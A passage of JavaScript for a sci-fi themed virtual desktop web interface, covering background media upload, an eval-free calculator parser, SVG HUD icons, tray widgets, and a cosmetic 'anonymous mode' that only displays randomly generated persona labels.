        vBgPlayPauseBtn.setAttribute('hidden', '');
        vBgStatusLbl.textContent = `Preset: ${V_WALLS[vWallIdx].toUpperCase()} (Upload .mp4, .png, .jpg, .jpeg)`;
        return;
      }

      vBgState = {
        kind: meta.kind,
        name: meta.name || 'Custom Background',
        opacity: Math.max(25, Math.min(100, Number(meta.opacity) || vBgState.opacity || 95)),
        fit: meta.fit === 'contain' ? 'contain' : 'cover',
        paused: false
      };
      if (vBgOpRange) vBgOpRange.value = String(vBgState.opacity);
      if (vBgOpValLbl) vBgOpValLbl.textContent = `${vBgState.opacity}%`;
      vBgObjectUrl = URL.createObjectURL(blob);
      const fitCls = vBgState.fit === 'contain' ? ' is-contain' : '';

      let mediaNode;
      if (vBgState.kind === 'video') {
        mediaNode = document.createElement('video');
        mediaNode.className = `cmd-vscreen-bg-media${fitCls}`;
        mediaNode.muted = true;
        mediaNode.defaultMuted = true;
        mediaNode.loop = true;
        mediaNode.autoplay = true;
        mediaNode.playsInline = true;
        mediaNode.preload = 'auto';
        mediaNode.setAttribute('muted', '');
        mediaNode.setAttribute('loop', '');
        mediaNode.setAttribute('autoplay', '');
        mediaNode.setAttribute('playsinline', '');
        mediaNode.addEventListener('loadeddata', () => {
          mediaNode.muted = true;
          mediaNode.play().catch(() => {});
        });
        mediaNode.addEventListener('error', () => {
          vBgStatusLbl.textContent = `Video codec warning: ${vBgState.name} (try H.264 .mp4 or .webm)`;
        });
        mediaNode.src = vBgObjectUrl;
        mediaNode.load();
        mediaNode.play().catch(() => {});
        vBgVideoEl = mediaNode;
        vBgPlayPauseBtn.removeAttribute('hidden');
        vBgPlayPauseBtn.textContent = '⏸ PAUSE VIDEO';
      } else {
        mediaNode = document.createElement('img');
        mediaNode.className = `cmd-vscreen-bg-media${fitCls}`;
        mediaNode.alt = '';
        mediaNode.decoding = 'async';
        mediaNode.addEventListener('error', () => {
          vBgStatusLbl.textContent = `Image decode error: ${vBgState.name}`;
        });
        mediaNode.src = vBgObjectUrl;
        vBgPlayPauseBtn.setAttribute('hidden', '');
      }
      mediaNode.style.setProperty('--vbg-opacity', String((vBgState.opacity / 100).toFixed(2)));
      vBgLayerEl.appendChild(mediaNode);
      vBgLayerEl.appendChild(SEC.el('div', { className: 'cmd-vscreen-bg-scrim' }));
      vBgLayerEl.classList.remove('is-empty');
      if (vDesktopEl) vDesktopEl.classList.add('has-custom-bg');
      vBgStatusLbl.textContent = `${vBgState.kind === 'video' ? '🎬 LOOPING VIDEO ACTIVE' : '🖼 IMAGE ACTIVE'}: ${vBgState.name}`;
    }

    async function handleVBgFileSelected(file) {
      if (!file) return;
      const lower = String(file.name || '').toLowerCase();
      const mime = String(file.type || '').toLowerCase();
      const isVideo = mime.startsWith('video/') || /\.(mp4|webm|ogg)$/i.test(lower);
      const isImage = mime.startsWith('image/') || /\.(png|jpe?g|webp|gif)$/i.test(lower);
      if (!isVideo && !isImage) {
        showToast('Unsupported file. Choose .mp4, .webm, .png, .jpg, .jpeg, .webp, or .gif');
        return;
      }
      if (file.size > 160 * 1024 * 1024) {
        showToast('Background media file must be 160 MB or smaller.');
        return;
      }
      const meta = {
        kind: isVideo ? 'video' : 'image',
        mime: mime || (isVideo ? 'video/mp4' : 'image/png'),
        name: cleanStrSafe(file.name, 70),
        opacity: vBgState.opacity,
        fit: vBgState.fit
      };
      applyVBgMediaDom(file, meta);
      await saveVBgRecord({ blob: file, ...meta });
      playDeckSfx('tty-auth-ok');
      showToast(`Virtual Screen ${isVideo ? 'Looping Video' : 'Image'} Background Applied!`);
    }

    function cleanStrSafe(s, maxLen) {
      return String(s || '').replace(/[\r\n\t]+/g, ' ').trim().slice(0, maxLen || 80);
    }

    // Restore persisted IndexedDB Virtual Screen Background Media cleanly on initialization
    loadVBgRecord().then((rec) => {
      if (rec && rec.blob) {
        applyVBgMediaDom(rec.blob, rec);
      }
    });

    const vBgFileInput = SEC.el('input', {
      type: 'file',
      id: 'cmd-vbg-file-input',
      className: 'cmd-vbg-file-input',
      accept: '.mp4,.webm,.png,.jpg,.jpeg,.webp,.gif,video/mp4,video/webm,image/png,image/jpeg,image/webp,image/gif'
    });
    vBgFileInput.addEventListener('change', () => {
      const f = vBgFileInput.files && vBgFileInput.files[0];
      if (f) handleVBgFileSelected(f);
      vBgFileInput.value = '';
    });

    const vBgOpValLbl = SEC.el('strong', { text: `${vBgState.opacity}%` });
    const vBgOpRange = SEC.el('input', {
      type: 'range',
      min: '25',
      max: '100',
      step: '5',
      value: String(vBgState.opacity),
      onInput: async (e) => {
        vBgState.opacity = Number(e.target.value);
        vBgOpValLbl.textContent = `${vBgState.opacity}%`;
        const m = vBgLayerEl.querySelector('.cmd-vscreen-bg-media');
        if (m) m.style.setProperty('--vbg-opacity', String((vBgState.opacity / 100).toFixed(2)));
        const existing = await loadVBgRecord();
        if (existing && existing.blob) await saveVBgRecord({ ...existing, opacity: vBgState.opacity });
      }
    });

    const vBgStudioEl = SEC.el('div', { id: 'cmd-vbg-studio', className: 'cmd-vbg-studio is-hidden' }, [
      SEC.el('div', { className: 'cmd-deck-toolbar' }, [
        SEC.el('span', { className: 'cmd-deck-sec-lbl', text: '🖼 VIRTUAL SCREEN BACKGROUND STUDIO' }),
        SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: '×', onClick: () => { vBgStudioOpen = false; vBgStudioEl.classList.add('is-hidden'); } })
      ]),
      vBgStatusLbl,
      vBgFileInput,
      SEC.el('div', { className: 'cmd-action-row' }, [
        SEC.el('button', {
          type: 'button',
          id: 'cmd-vbg-upload-btn',
          className: 'cmd-mini-btn cmd-mini-btn--ok',
          text: '⬆ UPLOAD IMAGE / LOOPING .MP4',
          onClick: () => vBgFileInput.click()
        }),
        vBgPlayPauseBtn
      ]),
      SEC.el('div', { className: 'cmd-setting-row' }, [
        SEC.el('span', { text: 'Background Brightness' }),
        vBgOpRange,
        vBgOpValLbl
      ]),
      SEC.el('div', { className: 'cmd-action-row' }, [
        SEC.el('button', {
          type: 'button',
          className: 'cmd-mini-btn',
          text: '⊡ FILL / COVER',
          onClick: async () => {
            vBgState.fit = 'cover';
            const m = vBgLayerEl.querySelector('.cmd-vscreen-bg-media');
            if (m) m.classList.remove('is-contain');
            const ex = await loadVBgRecord();
            if (ex && ex.blob) await saveVBgRecord({ ...ex, fit: 'cover' });
          }
        }),
        SEC.el('button', {
          type: 'button',
          className: 'cmd-mini-btn',
          text: '▭ FIT / CONTAIN',
          onClick: async () => {
            vBgState.fit = 'contain';
            const m = vBgLayerEl.querySelector('.cmd-vscreen-bg-media');
            if (m) m.classList.add('is-contain');
            const ex = await loadVBgRecord();
            if (ex && ex.blob) await saveVBgRecord({ ...ex, fit: 'contain' });
          }
        }),
        SEC.el('button', {
          type: 'button',
          id: 'cmd-vbg-clear-btn',
          className: 'cmd-mini-btn cmd-mini-btn--amber',
          text: '✕ REMOVE MEDIA',
          onClick: async () => {
            await clearVBgRecord();
            applyVBgMediaDom(null, null);
            playDeckSfx('close');
          }
        })
      ]),
      SEC.el('div', { className: 'cmd-deck-sec-lbl', text: 'BUILT-IN SCI-FI WALLPAPER PRESETS' }),
      SEC.el('div', { className: 'cmd-action-row' }, V_WALLS.map((wName, idx) =>
        SEC.el('button', {
          type: 'button',
          className: 'cmd-mini-btn',
          text: wName.toUpperCase(),
          onClick: async () => {
            vWallIdx = idx;
            vDesktopEl.dataset.vwall = wName;
            await clearVBgRecord();
            applyVBgMediaDom(null, null);
            playDeckSfx('tty-key');
          }
        })
      ))
    ]);

    // Safe arithmetic expression parser for Built-in Sci-Calc (ZERO eval / ZERO Function!)
    function safeCalcEval(exprRaw) {
      const cleaned = String(exprRaw || '').replace(/\s+/g, '');
      if (!cleaned || !/^[0-9+\-*/().%]+$/.test(cleaned)) return NaN;
      const tokens = cleaned.match(/\d+(?:\.\d+)?|[+\-*/()%]/g);
      if (!tokens) return NaN;
      let pos = 0;
      const parseExpr = () => {
        let left = parseTerm();
        while (tokens[pos] === '+' || tokens[pos] === '-') {
          const op = tokens[pos++];
          const right = parseTerm();
          left = op === '+' ? left + right : left - right;
        }
        return left;
      };
      const parseTerm = () => {
        let left = parseFactor();
        while (tokens[pos] === '*' || tokens[pos] === '/' || tokens[pos] === '%') {
          const op = tokens[pos++];
          const right = parseFactor();
          left = op === '*' ? left * right : op === '/' ? (right === 0 ? NaN : left / right) : left % right;
        }
        return left;
      };
      const parseFactor = () => {
        if (tokens[pos] === '-') { pos += 1; return -parseFactor(); }
        if (tokens[pos] === '+') { pos += 1; return parseFactor(); }
        if (tokens[pos] === '(') {
          pos += 1;
          const v = parseExpr();
          if (tokens[pos] === ')') pos += 1;
          return v;
        }
        const num = Number(tokens[pos++]);
        return Number.isFinite(num) ? num : NaN;
      };
      const val = parseExpr();
      return pos === tokens.length && Number.isFinite(val) ? val : NaN;
    }

    // --- Realistic Tactical Wireframe Vector SVG HUD Icons (Zero Generic Emoji / Zero AI Clipart) ---
    function buildHudSvgIcon(id, sizeCls, toneCls) {
      const ns = 'http://www.w3.org/2000/svg';
      const svg = document.createElementNS(ns, 'svg');
      svg.setAttribute('viewBox', '0 0 24 24');
      svg.setAttribute('aria-hidden', 'true');

      const add = (tag, attrs) => {
        const node = document.createElementNS(ns, tag);
        Object.entries(attrs).forEach(([k, v]) => node.setAttribute(k, String(v)));
        svg.appendChild(node);
      };

      // Corner HUD framing brackets for authentic tactical silhouette
      const addBrackets = () => {
        add('path', { d: 'M2 6V2h4M18 2h4v4M22 18v4h-4M6 22H2v-4', 'stroke-opacity': '0.55', 'stroke-width': '1.2' });
      };

      if (id === 'vworld') {
        add('circle', { cx: 12, cy: 12, r: 8 });
        add('ellipse', { cx: 12, cy: 12, rx: 3.6, ry: 8 });
        add('path', { d: 'M4.5 9.2h15M4.5 14.8h15M12 2v2M12 20v2M2 12h2M20 12h2' });
        add('ellipse', { cx: 12, cy: 12, rx: 10.5, ry: 3.6, transform: 'rotate(-24 12 12)', 'stroke-dasharray': '3 2' });
      } else if (id === 'vpwsh') {
        addBrackets();
        add('path', { d: 'M6.5 8.5L10.8 12 6.5 15.5M12 15.5h5.5', 'stroke-width': '1.9' });
      } else if (id === 'vfiles') {
        add('path', { d: 'M3 6.5h6l2 2h10v10.5H3z' });
        add('path', { d: 'M7 13h10M7 16h6', 'stroke-opacity': '0.75' });
      } else if (id === 'vapps') {
        add('rect', { x: 3.5, y: 3.5, width: 6.5, height: 6.5 });
        add('rect', { x: 14, y: 3.5, width: 6.5, height: 6.5 });
        add('rect', { x: 3.5, y: 14, width: 6.5, height: 6.5 });
        add('polygon', { points: '14,14 20.5,17.25 14,20.5' });
      } else if (id === 'vweb') {
        add('circle', { cx: 12, cy: 12, r: 9, 'stroke-dasharray': '4 2' });
        add('circle', { cx: 12, cy: 12, r: 5.2 });
        add('path', { d: 'M12 12l6.2-6.2M12 3v3M12 18v3M3 12h3M18 12h3' });
        add('circle', { cx: 15.5, cy: 8.5, r: 1.4, fill: 'currentColor' });
      } else if (id === 'vpad') {
        add('path', { d: 'M5 3h10l4 4v14H5z' });
        add('path', { d: 'M15 3v4h4M8 11h8M8 14.5h8M8 18h5' });
      } else if (id === 'vcalc') {
        add('rect', { x: 4, y: 3, width: 16, height: 18 });
        add('rect', { x: 6.5, y: 5.5, width: 11, height: 3.5 });
        add('path', { d: 'M7.5 12.5h2M11 12.5h2M14.5 12.5h2M7.5 15.5h2M11 15.5h2M14.5 15.5h2M7.5 18.5h5.5M14.5 18.5h2' });
      } else if (id === 'vtaskmgr') {
        addBrackets();
        add('path', { d: 'M3.5 13h4l2-5.5 3.2 9.5 2.3-5h5.5', 'stroke-width': '1.8' });
      } else if (id === 'vhud-sysmon') {
        add('circle', { cx: 12, cy: 12, r: 8.5, 'stroke-dasharray': '38 16' });
        add('circle', { cx: 12, cy: 12, r: 4.5, 'stroke-opacity': '0.55' });
        add('path', { d: 'M12 12l4.8-4.2' });
        add('circle', { cx: 12, cy: 12, r: 1.4, fill: 'currentColor' });
      } else if (id === 'vhud-threats') {
        add('polygon', { points: '12,2.5 20.5,7 20.5,16.5 12,21.5 3.5,16.5 3.5,7' });
        add('path', { d: 'M12 7.5v5.5M12 15.8v1.2M7.5 12h9', 'stroke-width': '1.7' });
      } else if (id === 'vhud-sats') {
        add('rect', { x: 9.5, y: 9.5, width: 5, height: 5 });
        add('rect', { x: 2.5, y: 6.5, width: 4.8, height: 4.8 });
        add('rect', { x: 16.7, y: 12.7, width: 4.8, height: 4.8 });
        add('path', { d: 'M7.3 9l2.2 1.8M14.5 13.2l2.2 1.8M5 18.5a7 7 0 0 1 6.5-2.5' });
      } else if (id === 'vhud-security') {
        add('path', { d: 'M12 2.5L4.5 5.8v6.2c0 4.8 3.2 8.2 7.5 9.5 4.3-1.3 7.5-4.7 7.5-9.5V5.8z' });
        add('rect', { x: 9.2, y: 11, width: 5.6, height: 4.5 });
        add('path', { d: 'M10.4 11V9.2a1.6 1.6 0 0 1 3.2 0V11' });
      } else if (id === 'vstart') {
        add('polygon', { points: '12,2 21,7 21,17 12,22 3,17 3,7' });
        add('circle', { cx: 12, cy: 12, r: 3 });
      } else if (id === 'vbg') {
        add('rect', { x: 3, y: 4.5, width: 18, height: 15 });
        add('path', { d: 'M3 16l5-5 4 4 3-3 6 5' });
        add('circle', { cx: 8.5, cy: 8.5, r: 1.4 });
      } else if (id === 'vwof') {
        add('path', { d: 'M7 4h10v5a5 5 0 0 1-10 0V4z' });
        add('path', { d: 'M7 6H4v2.5A2.5 2.5 0 0 0 6.5 11H7M17 6h3v2.5A2.5 2.5 0 0 1 17.5 11H17' });
        add('path', { d: 'M12 14v4M8.5 20h7M10 18h4' });
        add('circle', { cx: 12, cy: 8.5, r: 1.3, fill: 'currentColor' });
      } else if (id === 'vlock') {
        add('rect', { x: 5.5, y: 10.5, width: 13, height: 9.5 });
        add('path', { d: 'M8.5 10.5V7.5a3.5 3.5 0 0 1 7 0v3M12 14v2.5' });
      } else if (id === 'vdisplay-cfg') {
        add('rect', { x: 2.5, y: 4, width: 19, height: 12.5 });
        add('path', { d: 'M9 20h6M12 16.5V20M6 8h5M6 11h8' });
      } else if (id === 'vwifi') {
        add('path', { d: 'M3.5 9.5a12 12 0 0 1 17 0M6.8 13a7.5 7.5 0 0 1 10.4 0M10 16.5a3 3 0 0 1 4 0' });
        add('circle', { cx: 12, cy: 19.5, r: 1, fill: 'currentColor' });
      } else if (id === 'vvol') {
        add('polygon', { points: '4,10 8.5,10 13,6 13,18 8.5,14 4,14' });
        add('path', { d: 'M16 9a4.5 4.5 0 0 1 0 6M18.5 6.5a8 8 0 0 1 0 11' });
      } else if (id === 'vaudit') {
        addBrackets();
        add('circle', { cx: 11, cy: 11, r: 5.2 });
        add('path', { d: 'M15 15l4.5 4.5M8.5 11h5M11 8.5v5' });
      } else if (id === 'vshield') {
        add('path', { d: 'M12 2.2L4.2 5.6v6.3c0 5.1 3.3 8.6 7.8 9.9 4.5-1.3 7.8-4.8 7.8-9.9V5.6z' });
        add('path', { d: 'M8.5 12.2l2.4 2.4 4.8-5', 'stroke-width': '1.8' });
      } else if (id === 'vtrace') {
        add('circle', { cx: 12, cy: 12, r: 8.5, 'stroke-dasharray': '3 2' });
        add('circle', { cx: 12, cy: 12, r: 4.2 });
        add('path', { d: 'M12 2v4M12 18v4M2 12h4M18 12h4' });
      } else if (id === 'vproxy') {
        add('circle', { cx: 5.5, cy: 12, r: 2.5 });
        add('circle', { cx: 12, cy: 6.5, r: 2.5 });
        add('circle', { cx: 18.5, cy: 12, r: 2.5 });
        add('circle', { cx: 12, cy: 17.5, r: 2.5 });
        add('path', { d: 'M7.6 10.4L10.2 8.2M13.8 8.2l2.6 2.2M16.4 13.6l-2.6 2.2M10.2 15.8l-2.6-2.2' });
      } else if (id === 'vvpn') {
        add('rect', { x: 4, y: 10.5, width: 16, height: 9.5, rx: 1.5 });
        add('path', { d: 'M7.5 10.5V7.5a4.5 4.5 0 0 1 9 0v3M12 14v3' });
      } else if (id === 'vanon') {
        add('path', { d: 'M3 13c2.5-5 15.5-5 18 0-2.5 5-15.5 5-18 0z' });
        add('circle', { cx: 12, cy: 13, r: 2.6 });
        add('path', { d: 'M4 5l16 14', 'stroke-dasharray': '2.5 2' });
      } else if (id === 'vcontrol') {
        add('path', { d: 'M4 7h16M4 12h16M4 17h16' });
        add('circle', { cx: 8.5, cy: 7, r: 2, fill: 'currentColor' });
        add('circle', { cx: 15.5, cy: 12, r: 2, fill: 'currentColor' });
        add('circle', { cx: 10.5, cy: 17, r: 2, fill: 'currentColor' });
      } else if (id === 'vleak') {
        add('circle', { cx: 12, cy: 12, r: 8.5 });
        add('path', { d: 'M12 7v5l3.5 2M8.5 3.5L6 6M15.5 3.5L18 6' });
        add('circle', { cx: 12, cy: 12, r: 1.8, fill: 'currentColor' });
      } else if (id === 'vdfir') {
        add('path', { d: 'M12 2.5L4.5 5.8v6.2c0 4.8 3.2 8.2 7.5 9.5 4.3-1.3 7.5-4.7 7.5-9.5V5.8z' });
        add('circle', { cx: 11.5, cy: 11.5, r: 2.8 });
        add('path', { d: 'M13.7 13.7l2.6 2.6' });
      } else if (id === 'vbrowser') {
        add('circle', { cx: 12, cy: 12, r: 9 });
        add('ellipse', { cx: 12, cy: 12, rx: 4, ry: 9 });
        add('path', { d: 'M3.5 9h17M3.5 15h17' });
      } else if (id === 'vcctv') {
        add('rect', { x: 2.5, y: 7, width: 13.5, height: 8.5, rx: 1 });
        add('path', { d: 'M16 9.5l5.5-2.5v8.5L16 13M8 15.5l-2.5 5M5.5 20.5h7' });
        add('circle', { cx: 6.5, cy: 11.2, r: 1.5, fill: 'currentColor' });
      } else if (id === 'vmanual') {
        add('path', { d: 'M4 4.5h6.5a2 2 0 0 1 1.5.7 2 2 0 0 1 1.5-.7H20v14.5h-6.5a2 2 0 0 0-1.5.7 2 2 0 0 0-1.5-.7H4zM12 5.2v14.5' });
      } else {
        addBrackets();
        add('circle', { cx: 12, cy: 12, r: 4 });
      }

      const cls = `cmd-hud-ico${sizeCls ? ` cmd-hud-ico--${sizeCls}` : ''}${toneCls ? ` cmd-hud-ico--${toneCls}` : ''}`;
      return SEC.el('span', { className: cls }, [svg]);
    }

    const vTaskbarPillsEl = SEC.el('div', { className: 'cmd-vtaskbar__left' });
    const vStartBtn = SEC.el('button', {
      type: 'button',
      id: 'cmd-vstart-btn',
      className: 'cmd-vstart-btn',
      onClick: (e) => {
        e.stopPropagation();
        vStartMenuOpen = !vStartMenuOpen;
        vStartMenuEl.classList.toggle('is-hidden', !vStartMenuOpen);
        vStartBtn.classList.toggle('is-active', vStartMenuOpen);
      }
    }, [buildHudSvgIcon('vstart', 'sm', ''), SEC.el('span', { text: 'FS-OS' })]);
    const vTrayStatsEl = SEC.el('span', { text: 'CPU --% • RAM --%' });
    const vTrayDateEl = SEC.el('span', { text: '--/--/----' });
    const vTrayClockEl = SEC.el('span', { text: '--:--:--' });
    const vTrayVolPctLbl = SEC.el('span', { text: `${Math.round((uiState.sfxVolume || 0.72) * 100)}%` });
    const vTrayNetLbl = SEC.el('span', { text: navigator.onLine ? 'WI-FI LIVE' : 'OFFLINE' });

    // Shared Live Working Cyber Anonymous Mode Session Identity Engine (Works for BOTH Visitor & Admin Clearance!)
    const ANON_PROFILES = [
      { id: 'ID-01 CH', code: 'CH', city: 'Zurich', country: 'Switzerland', tz: 'Europe/Zurich', lang: 'de-CH', ipPrefix: '185.220.101', ua: 'Linux x86_64 • CyberBrowser/3.3 (Tor-ESR/128)' },
      { id: 'ID-02 NL', code: 'NL', city: 'Amsterdam', country: 'Netherlands', tz: 'Europe/Amsterdam', lang: 'en-GB', ipPrefix: '185.220.102', ua: 'Linux x86_64 • CyberBrowser/3.3 (Privacy-ZeroTrace)' },
      { id: 'ID-03 IS', code: 'IS', city: 'Reykjavik', country: 'Iceland', tz: 'Atlantic/Reykjavik', lang: 'en-US', ipPrefix: '193.189.100', ua: 'Linux x86_64 • CyberBrowser/3.3 (Stealth-Nordic)' },
      { id: 'ID-04 JP', code: 'JP', city: 'Tokyo', country: 'Japan', tz: 'Asia/Tokyo', lang: 'en-US', ipPrefix: '103.251.167', ua: 'Linux x86_64 • CyberBrowser/3.3 (APAC-Shield)' },
      { id: 'ID-05 DE', code: 'DE', city: 'Frankfurt', country: 'Germany', tz: 'Europe/Berlin', lang: 'en-GB', ipPrefix: '176.10.99', ua: 'Linux x86_64 • CyberBrowser/3.3 (EU-Ephemeral)' }
    ];
    const ANON_STORE_KEY = 'fs_vdisplay_anon_state_v37';
    const randHex = (len) => {
      try {
        const arr = new Uint8Array(Math.ceil(len / 2));
        global.crypto.getRandomValues(arr);
        return Array.from(arr).map((b) => b.toString(16).padStart(2, '0')).join('').slice(0, len).toUpperCase();
      } catch (_e) {
        return Math.random().toString(16).slice(2, 2 + len).toUpperCase().padEnd(len, 'A');
      }
    };
    const buildMaskedPersona = (slotIdx, prevRot) => {
      const p = ANON_PROFILES[((Number(slotIdx) || 0) % ANON_PROFILES.length + ANON_PROFILES.length) % ANON_PROFILES.length];
      const oct = 14 + (parseInt(randHex(2), 16) % 228);
      const mac = `02:${randHex(2)}:${randHex(2)}:${randHex(2)}:${randHex(2)}:${randHex(2)}`;
      return {
        active: true,
        slotIdx: ANON_PROFILES.indexOf(p),
        profileId: p.id,
        code: p.code,
        exitLabel: `${p.city}, ${p.country} (${p.code})`,
        hostname: `anon-${p.code.toLowerCase()}-${randHex(4).toLowerCase()}`,
        maskedIp: `${p.ipPrefix}.${oct}`,
        mac,
        fpId: `FP-${randHex(12)}`,
        tz: p.tz,
        lang: p.lang,
        ua: p.ua,
        rotations: (Number(prevRot) || 0) + 1,
        rotatedAt: new Date().toISOString().replace('T', ' ').slice(0, 19) + ' UTC'
      };
    };
    let vAnonState = { active: false, slotIdx: 0, profileId: 'ID-01 CH', code: 'CH', exitLabel: 'Direct / Standby', hostname: '', maskedIp: '', mac: '', fpId: '', tz: '', lang: '', ua: '', rotations: 0, rotatedAt: '' };
    try {
      const rawAnon = (global.localStorage && global.localStorage.getItem(ANON_STORE_KEY)) || (global.sessionStorage && global.sessionStorage.getItem(ANON_STORE_KEY));
      if (rawAnon) {
        const parsedAnon = JSON.parse(rawAnon);
        if (parsedAnon && typeof parsedAnon === 'object') vAnonState = Object.assign(vAnonState, parsedAnon);
      }
    } catch (_e) { /* default standby */ }
    const saveAnonState = () => {
      try {
        if (global.localStorage) global.localStorage.setItem(ANON_STORE_KEY, JSON.stringify(vAnonState));
        if (global.sessionStorage) global.sessionStorage.setItem(ANON_STORE_KEY, JSON.stringify(vAnonState));
      } catch (_e) { /* ignore */ }
    };

    // Persistent V-DISPLAY Workspace & Mobile Session State Engine (Survives hiding/closing mobile browsers & app switching; resets cleanly on Reboot/Reset Session or logout!)
    const VDISP_STATE_KEY = 'fs_vdisplay_state_v1';
    const VBR_SESSION_KEY = 'fs_vbrowser_session_v33';
    let vRestoringState = false;
    function saveVDisplaySessionState(explicitOpenFlag) {
      if (vRestoringState) return;
      try {
        if (!global.localStorage) return;
        const openApps = [];
        vOpenWindows.forEach((w, id) => {
          if (id === 'vlock-notice') return;
          openApps.push({
            id,
            minimized: Boolean(w.minimized),
            maximized: Boolean(w.maximized),
            left: w.el ? (w.el.style.left || '') : '',
            top: w.el ? (w.el.style.top || '') : '',
            width: w.el ? (w.el.style.width || '') : '',
            height: w.el ? (w.el.style.height || '') : '',
            z: w.el ? (Number(w.el.style.zIndex) || 10) : 10
          });
        });
        openApps.sort((a, b) => a.z - b.z);
        const roleNow = getTerminalRole();
        const payload = {
          open: typeof explicitOpenFlag === 'boolean' ? explicitOpenFlag : Boolean(vDisplayVisible),
          full: Boolean(vDisplayFull),
          visitorActive: roleNow === 'user' || roleNow === 'admin',
          openApps,
          savedAt: Date.now()
        };
        global.localStorage.setItem(VDISP_STATE_KEY, JSON.stringify(payload));
      } catch (_e) { /* ignore quota */ }
    }
    function resetVDisplaySession(runRebootAnim) {
      try {
        if (global.localStorage) {
          global.localStorage.removeItem(VDISP_STATE_KEY);
          global.localStorage.removeItem(VBR_SESSION_KEY);
          global.localStorage.removeItem(ANON_STORE_KEY);
        }
        if (global.sessionStorage) global.sessionStorage.removeItem(ANON_STORE_KEY);
      } catch (_e) { /* ignore */ }
      Array.from(vOpenWindows.keys()).forEach((id) => closeVirtualWindowById(id));
      vAnonState = { active: false, slotIdx: 0, profileId: 'ID-01 CH', code: 'CH', exitLabel: 'Direct / Standby', hostname: '', maskedIp: '', mac: '', fpId: '', tz: '', lang: '', ua: '', rotations: 0, rotatedAt: '' };
      syncAnonEverywhere();
      if (runRebootAnim) {
        vOsBootPlayed = false;
        playVirtualOsBoot(true);
        showToast('CyberDeckOS V-Display rebooted — fresh session started!');
      }
    }
    const vTrayAnonBtn = SEC.el('button', {
      type: 'button',
      id: 'cmd-vtray-anon-btn',
      className: 'cmd-mini-btn',
      text: 'ANON: OFF',
      title: 'Cyber Anonymous Mode — Click to manage or rotate active masked identity',
      onClick: () => launchVirtualApp('vanon')
    });
    const syncAnonEverywhere = () => {
      saveAnonState();
      if (vAnonState.active) {
        vTrayAnonBtn.textContent = `🛡 ANON: ${vAnonState.profileId}`;
        vTrayAnonBtn.className = 'cmd-mini-btn cmd-mini-btn--ok is-active';
      } else {
        vTrayAnonBtn.textContent = 'ANON: OFF';
        vTrayAnonBtn.className = 'cmd-mini-btn';
      }
      if (typeof syncVClockAndTelemetry === 'function') syncVClockAndTelemetry();
      try {
        document.querySelectorAll('[data-vbr-anon-pill]').forEach((node) => {
          node.textContent = vAnonState.active
            ? `🛡 ANON ID: ${vAnonState.hostname} (${vAnonState.code} • ${vAnonState.fpId.slice(0, 9)})`
            : 'MODE: DIRECT SESSION';
        });
      } catch (_e) { /* ignore */ }
    };
    const engageOrRotateAnon = (slotIdx, announce) => {
      const nextIdx = typeof slotIdx === 'number' ? slotIdx : vAnonState.slotIdx;
      vAnonState = buildMaskedPersona(nextIdx, vAnonState.rotations);
      syncAnonEverywhere();
      if (announce !== false) {
        showToast(`Anonymous Identity Active → ${vAnonState.profileId} (${vAnonState.hostname} • ${vAnonState.fpId})`);
      }
      if (vOpenWindows.has('vanon')) {
        const w = vOpenWindows.get('vanon');
        populateVirtualWindowBody('vanon', w.bodyEl, w);
      }
      if (vOpenWindows.has('vleak')) {
        const w = vOpenWindows.get('vleak');
        populateVirtualWindowBody('vleak', w.bodyEl, w);
      }
    };
    const disengageAnon = () => {
      vAnonState.active = false;
      syncAnonEverywhere();
      showToast('Cyber Anonymous Mode set to Standby (Direct Session)');
      if (vOpenWindows.has('vanon')) {
        const w = vOpenWindows.get('vanon');
        populateVirtualWindowBody('vanon', w.bodyEl, w);
      }
      if (vOpenWindows.has('vleak')) {
        const w = vOpenWindows.get('vleak');
        populateVirtualWindowBody('vleak', w.bodyEl, w);
      }
    };

    const vVolRange = SEC.el('input', {
      type: 'range',
      id: 'cmd-vtray-vol-range',
      min: '0',
      max: '100',
      step: '2',
      value: String(Math.round((uiState.sfxVolume || 0.72) * 100)),
      onInput: (e) => {
        const pct = Number(e.target.value);
        uiState.sfxVolume = pct / 100;
        if (pct === 0) {
          uiState.sfxProfile = 'muted';
          vTrayVolPctLbl.textContent = 'MUTE';
        } else {
          if (uiState.sfxProfile === 'muted') uiState.sfxProfile = 'loud';
          vTrayVolPctLbl.textContent = `${pct}%`;
        }
        vVolRangeValLbl.textContent = `${pct}%`;
      }
    });
    const vVolRangeValLbl = SEC.el('strong', { text: `${Math.round((uiState.sfxVolume || 0.72) * 100)}%` });
    const vTrayVolPopEl = SEC.el('div', { id: 'cmd-vtray-vol-pop', className: 'cmd-vtray-pop is-hidden' }, [
      SEC.el('div', { className: 'cmd-deck-toolbar' }, [
        SEC.el('span', { className: 'cmd-deck-sec-lbl', text: 'AUDIO & SFX VOLUME MIXER' }),
        SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: '×', onClick: () => { vVolPopOpen = false; vTrayVolPopEl.classList.add('is-hidden'); } })
      ]),
      SEC.el('div', { className: 'cmd-setting-row' }, [SEC.el('span', { text: 'Master Volume' }), vVolRange, vVolRangeValLbl]),
      SEC.el('div', { className: 'cmd-action-row' }, [
        SEC.el('button', {
          type: 'button',
          className: 'cmd-mini-btn',
          text: 'MUTE / UNMUTE',
          onClick: () => {
            if (uiState.sfxProfile === 'muted') {
              uiState.sfxProfile = 'loud';
              if (uiState.sfxVolume <= 0) uiState.sfxVolume = 0.72;
              vVolRange.value = String(Math.round(uiState.sfxVolume * 100));
              vVolRangeValLbl.textContent = `${Math.round(uiState.sfxVolume * 100)}%`;
              vTrayVolPctLbl.textContent = `${Math.round(uiState.sfxVolume * 100)}%`;
              playHudSfx('tty-auth-ok');
            } else {
              uiState.sfxProfile = 'muted';
              vTrayVolPctLbl.textContent = 'MUTE';
            }
          }
        }),
        SEC.el('button', { type: 'button', className: 'cmd-mini-btn cmd-mini-btn--ok', text: 'TEST SFX', onClick: () => playHudSfx('tty-auth-ok') })
      ])
    ]);

    const vTrayNetBodyEl = SEC.el('div', { className: 'cmd-deck-card' });
    const vTrayNetPopEl = SEC.el('div', { id: 'cmd-vtray-net-pop', className: 'cmd-vtray-pop is-hidden' }, [
      SEC.el('div', { className: 'cmd-deck-toolbar' }, [
        SEC.el('span', { className: 'cmd-deck-sec-lbl', text: 'WI-FI / NETWORK & ISP TELEMETRY' }),
        SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: '×', onClick: () => { vNetPopOpen = false; vTrayNetPopEl.classList.add('is-hidden'); } })
      ]),
      vTrayNetBodyEl
    ]);

    function renderVNetPopContent() {
      vTrayNetBodyEl.textContent = '';
